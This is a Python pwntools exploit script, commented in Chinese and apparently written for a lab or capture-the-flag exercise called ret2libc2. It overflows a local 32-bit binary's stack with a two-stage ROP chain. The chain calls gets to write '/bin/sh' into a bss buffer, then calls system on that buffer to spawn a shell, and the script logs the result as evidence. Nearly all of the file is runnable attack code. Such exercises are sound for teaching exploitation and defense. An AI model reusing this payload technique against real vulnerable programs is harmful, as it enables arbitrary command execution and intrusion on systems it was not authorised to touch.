#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
CLS-05 ret2libc2 利用脚本
==========================
两阶段 ROP 栈布局（i386 cdecl，参数在栈上）：

  padding
  gets@plt                <- 第一次返回：调用 gets
  pop ebx ; ret           <- gets 的“返回地址”，执行时弹出 gets 的参数 buf2，平衡栈
  buf2                    <- gets 的参数：读到 bss
  system@plt              <- 平衡后跳到 system
  0xDEADBEEF              <- system 的占位返回地址
  buf2                    <- system 的参数，此时内容已是 "/bin/sh"

第一次 ROP 触发 gets 后，再向进程发送一行 "/bin/sh"，随后 system 执行它。
"""
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent.parent.parent / "common"))
import pwnkit                                        # noqa: E402
from pwn import p32, log                            # noqa: E402

BINARY = str(Path(__file__).resolve().parent / "ret2libc2")


def main() -> int:
    elf = pwnkit.setup(BINARY)
    pwnkit.assert_offset(BINARY, pwnkit.CANONICAL_OFFSET)

    gets_plt = elf.plt["gets"]
    system_plt = elf.plt["system"]
    buf2 = elf.symbols["buf2"]
    pop_ebx = pwnkit.find_gadget(BINARY, "pop ebx ; ret")

    log.info(f"gets@plt   = {gets_plt:#x}")
    log.info(f"system@plt = {system_plt:#x}")
    log.info(f"buf2       = {buf2:#x}")
    log.info(f"pop ebx;ret= {pop_ebx:#x}")

    payload = b"A" * pwnkit.CANONICAL_OFFSET
    payload += p32(gets_plt)
    payload += p32(pop_ebx)          # gets 返回处：弹出一个栈元素（buf2 参数）
    payload += p32(buf2)             # gets(buf2)
    payload += p32(system_plt)
    payload += p32(0xDEADBEEF)
    payload += p32(buf2)             # system(buf2)

    io = pwnkit.start(BINARY)
    io.recvline()                    # daily_task 的 echo
    io.sendline(payload)
    # 阶段一：gets(buf2) 正在等待输入，写入命令字符串
    io.sendline(b"/bin/sh\x00")

    ok, data = pwnkit.check_shell(io)
    print(data.decode("utf-8", "replace"))
    pwnkit.save_evidence(__file__, f"run_{pwnkit.stamp()}.log",
                         data.decode("utf-8", "replace"))

    if ok:
        log.success("ret2libc2 先写字符串后调用 system 成功")
        return 0
    log.failure("ret2libc2 利用失败")
    return 1


if __name__ == "__main__":
    sys.exit(main())
